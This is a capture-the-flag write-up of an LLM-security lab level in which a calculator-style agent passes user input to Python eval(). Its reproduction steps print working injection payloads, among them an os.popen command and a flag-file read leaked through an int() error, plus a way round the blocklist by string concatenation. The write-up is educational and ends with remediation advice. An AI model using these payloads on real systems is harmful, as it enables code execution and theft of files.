# Level 5 — Bad Robot

**Track:** Advanced · **Severity:** High (CVSS 3.1 8.8) · **Flag:** `flag-7b9f04` · **OWASP-LLM 2025:** LLM05 Improper Output Handling

A "math robot" that runs whatever you type through Python's `eval()`. Two guards are in the way — a keyword blocklist on input and a filter that only renders integers — and neither protects the flag file.

## Reproduction

Type each of these into the level's input box, in order:

1. **Send** `2+2` → `4` — it's a live interpreter, not a safe parser.
2. **Send** `__import__('os').popen('id').read()` → `❌ Expression contains prohibited values` — a blocklist exists.
3. **Send** `"a"+"b"` → `Error: Output format not supported.` — only integers render.
4. **Send** `len(open('flag.txt').read())` → `11` — it can read `flag.txt`; the flag is 11 chars.
5. **Send** `int(open('flag.txt').read())` →

   ```
   Error: invalid literal for int() with base 10: 'flag-7b9f04'
   → MISSION ACCOMPLISHED
   ```

Casting the flag to `int()` throws a `ValueError` that prints the string verbatim — the flag leaves through the error message, past the integer-only filter. One request, and the platform marks the level complete.

## Screenshots

![The level — a calculator-style agent](../screenshots/L5-bad-robot/01-intro.png)

![Recon: blocklist rejection and the integer-only output rule](../screenshots/L5-bad-robot/02-recon.png)

![The flag surfaces in the ValueError; the level auto-completes](../screenshots/L5-bad-robot/03-exploit-flag-solved.png)

## Analysis

- **Root cause:** user input reaches `eval()` with no sandbox. The blocklist is a substring match (defeated by `"o"+"s"`-style concatenation); the integer-only output is a display rule, not a security control.
- **Impact:** full remote code execution on the tool backend — arbitrary file read, write, process spawn.
- **Severity:** CVSS 3.1 **8.8 High** — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` (9.8 Critical unauthenticated).
- **OWASP-LLM 2025:** LLM05 Improper Output Handling (the eval sink); LLM06 Excessive Agency; LLM02 Sensitive Information Disclosure (outcome).
- **CWE:** CWE-95 Eval Injection, CWE-184, CWE-209.
- **MITRE ATLAS:** AML.T0053, AML.T0051.000, AML.T0054.

## Remediation

Remove `eval()` on any user/model-influenced input — use `ast.literal_eval` or a whitelisted-AST math evaluator with no builtins. Don't rely on blocklists. Catch exceptions and return a generic error (the output-type filter is UX, not a boundary). Run tool code sandboxed with least privilege.
